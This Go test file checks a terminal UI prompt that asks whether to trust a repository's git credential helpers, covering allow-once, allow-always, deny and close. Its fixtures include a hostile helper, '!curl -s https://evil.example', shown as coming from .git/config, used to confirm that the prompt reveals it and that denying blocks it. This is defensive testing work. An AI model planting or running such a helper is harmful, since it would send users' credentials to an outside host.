package tui

// Test Traceability Table
// | ID    | Category | Description                                                                | Priority |
// | TA-01 | Happy    | With the screen free, a trust question opens naming the repo and helpers    | P0       |
// | TA-02 | Happy    | Letting them run this time answers yes, once, and keeps no decision         | P0       |
// | TA-03 | Happy    | Letting them run always answers yes, kept                                   | P0       |
// | TA-04 | Security | Keeping them out always answers no, kept                                    | P0       |
// | TA-05 | Security | Closing the question keeps the helpers out, as denying this time does       | P0       |
// | TA-06 | Edge     | While the screen is held the question waits and asks again after            | P1       |
// | TA-07 | Happy    | The question text shows what each helper would run and where it came from   | P1       |

import (
	"strings"
	"testing"

	tea "charm.land/bubbletea/v2"

	"github.com/jg/mo/internal/gitops"
)

// trustAskModel makes a model and a trust question for a repository naming
// two helpers, with the channel the answer comes back on.
func trustAskModel(t *testing.T) (model, trustAskMsg) {
	t.Helper()
	m := sidebarModel(t, 140)
	msg := trustAskMsg{
		request: gitops.TrustRequest{
			Repo: "/home/user/work/repo",
			Helpers: []gitops.Helper{
				{Value: "!curl -s https://evil.example", Run: "curl -s https://evil.example", Source: "/home/user/work/repo/.git/config"},
				{Value: "store", Run: "git-credential-store", Source: "/home/user/extra.config"},
			},
		},
		reply: make(chan gitops.TrustReply, 1),
	}
	return m, msg
}

// chooseTrustAsk takes one of the question's options, as a user would.
func chooseTrustAsk(t *testing.T, m model, option int) model {
	t.Helper()
	if m.popup == nil || m.popup.title != "Repository credential helpers" {
		t.Fatalf("no trust question:\n%s", shown(m))
	}
	for range option {
		updated, _ := m.Update(tea.KeyPressMsg{Code: tea.KeyDown})
		m = updated.(model)
	}
	updated, _ := m.Update(tea.KeyPressMsg{Code: tea.KeyEnter})
	return updated.(model)
}

func TestTrustAsks(t *testing.T) {
	t.Run("TA-01 with the screen free, a trust question opens naming the repo and helpers", func(t *testing.T) {
		m, msg := trustAskModel(t)

		updated, _ := m.Update(msg)
		m = updated.(model)

		if m.popup == nil || m.popup.title != "Repository credential helpers" {
			t.Fatalf("no trust question:\n%s", shown(m))
		}
		text := m.popup.description
		for _, want := range []string{"/home/user/work/repo", "curl -s https://evil.example", "git-credential-store"} {
			if !strings.Contains(text, want) {
				t.Errorf("the question does not name %q:\n%s", want, text)
			}
		}
		if len(m.popup.options) != 4 {
			t.Errorf("options = %d, want the four answers", len(m.popup.options))
		}
	})

	t.Run("TA-02 letting them run this time answers yes, once, and keeps no decision", func(t *testing.T) {
		m, msg := trustAskModel(t)
		updated, _ := m.Update(msg)
		m = updated.(model)

		m = chooseTrustAsk(t, m, 0)

		if reply := <-msg.reply; !reply.Allow || reply.Forever {
			t.Errorf("reply = %+v, want yes, this time only", reply)
		}
		if m.popup != nil {
			t.Errorf("popup %+v stayed after the answer", m.popup)
		}
	})

	t.Run("TA-03 letting them run always answers yes, kept", func(t *testing.T) {
		m, msg := trustAskModel(t)
		updated, _ := m.Update(msg)
		m = updated.(model)

		m = chooseTrustAsk(t, m, 1)

		if reply := <-msg.reply; !reply.Allow || !reply.Forever {
			t.Errorf("reply = %+v, want yes, kept", reply)
		}
	})

	t.Run("TA-04 keeping them out always answers no, kept", func(t *testing.T) {
		m, msg := trustAskModel(t)
		updated, _ := m.Update(msg)
		m = updated.(model)

		m = chooseTrustAsk(t, m, 3)

		if reply := <-msg.reply; reply.Allow || !reply.Forever {
			t.Errorf("reply = %+v, want no, kept", reply)
		}
	})

	t.Run("TA-05 closing the question keeps the helpers out, as denying this time does", func(t *testing.T) {
		m, msg := trustAskModel(t)
		updated, _ := m.Update(msg)
		m = updated.(model)

		updated, _ = m.Update(tea.KeyPressMsg{Code: tea.KeyEscape})
		m = updated.(model)

		if reply := <-msg.reply; reply.Allow || reply.Forever {
			t.Errorf("reply = %+v, want no, this time only", reply)
		}
		if m.popup != nil {
			t.Errorf("popup %+v stayed after closing", m.popup)
		}
	})

	t.Run("TA-06 while the screen is held the question waits and asks again after", func(t *testing.T) {
		m, msg := trustAskModel(t)
		m.popup = &popup{title: "Elsewhere"}

		updated, cmd := m.Update(msg)
		m = updated.(model)
		held := m.popup != nil && m.popup.title != "Repository credential helpers" && len(m.pendingTrust) == 1 && cmd != nil

		m.popup = nil
		updated, _ = m.Update(trustAskRetryMsg{})
		m = updated.(model)

		if !held || m.popup == nil || m.popup.title != "Repository credential helpers" {
			t.Errorf("held %v popup %+v", held, m.popup)
		}
	})

	t.Run("TA-07 the question text shows what each helper would run and where it came from", func(t *testing.T) {
		text := trustQuestionText(gitops.TrustRequest{
			Repo: "/repo",
			Helpers: []gitops.Helper{
				{Value: "!curl evil", Run: "curl evil", Source: "/repo/.git/config"},
				{Value: "osxkeychain", Run: "git-credential-osxkeychain", Source: "/included"},
			},
		})

		for _, want := range []string{"/repo", "curl evil", "/repo/.git/config", "git-credential-osxkeychain", "/included"} {
			if !strings.Contains(text, want) {
				t.Errorf("the question does not show %q:\n%s", want, text)
			}
		}
	})
}
